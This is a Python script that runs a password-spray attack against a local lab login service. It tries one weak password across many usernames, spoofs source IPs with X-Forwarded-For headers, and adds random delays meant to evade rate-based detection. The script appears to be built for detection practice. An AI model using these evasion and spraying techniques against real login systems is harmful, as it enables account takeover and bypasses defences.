"""
Real Password Spray Attacker
Classic spray pattern: ONE common password tried against MANY usernames,
requests spread across MANY simulated source IPs — few attempts per IP
so no single IP crosses a simple brute-force threshold.
Every request is real HTTP traffic against vulnerable_spray_target.py.
"""
import requests
import time
import random

TARGET = "http://127.0.0.1:5002/login"

USERNAMES = ["admin", "administrator", "root", "sa", "guest", "backup",
             "test", "mudasir", "svc_account", "helpdesk"]

# spray pattern: same weak password tried against every user
SPRAY_PASSWORD = "Summer2026!"
# eventually try the correct password once to prove spray succeeds
CORRECT_PASSWORD = "S0cAnalyst2026"

# simulated distributed source IPs — realistic botnet/proxy pool size
FAKE_SOURCE_IPS = [f"185.220.101.{n}" for n in range(10, 25)]  # 15 IPs

def spoofed_ip():
    return random.choice(FAKE_SOURCE_IPS)

def main():
    attempts = 0
    for user in USERNAMES:
        attempts += 1
        ip = spoofed_ip()
        try:
            r = requests.post(
                TARGET,
                data={"username": user, "password": SPRAY_PASSWORD},
                headers={"X-Forwarded-For": ip},
                timeout=3
            )
            print(f"[{attempts}] ip={ip} user={user} pw=spray -> {r.status_code}")
        except requests.exceptions.ConnectionError:
            print("[!] Target not running — start vulnerable_spray_target.py first")
            return
        time.sleep(random.uniform(2, 5))  # slow-and-low, evades rate-based detection too

    # final real attempt with correct password from yet another spoofed IP
    ip = spoofed_ip()
    r = requests.post(
        TARGET,
        data={"username": "mudasir", "password": CORRECT_PASSWORD},
        headers={"X-Forwarded-For": ip},
        timeout=3
    )
    print(f"[+] Final attempt ip={ip} user=mudasir correct_pw -> {r.status_code} {r.json()}")
    print(f"[-] Spray complete: {attempts} usernames sprayed across {len(set(FAKE_SOURCE_IPS))} possible source IPs")

if __name__ == "__main__":
    main()
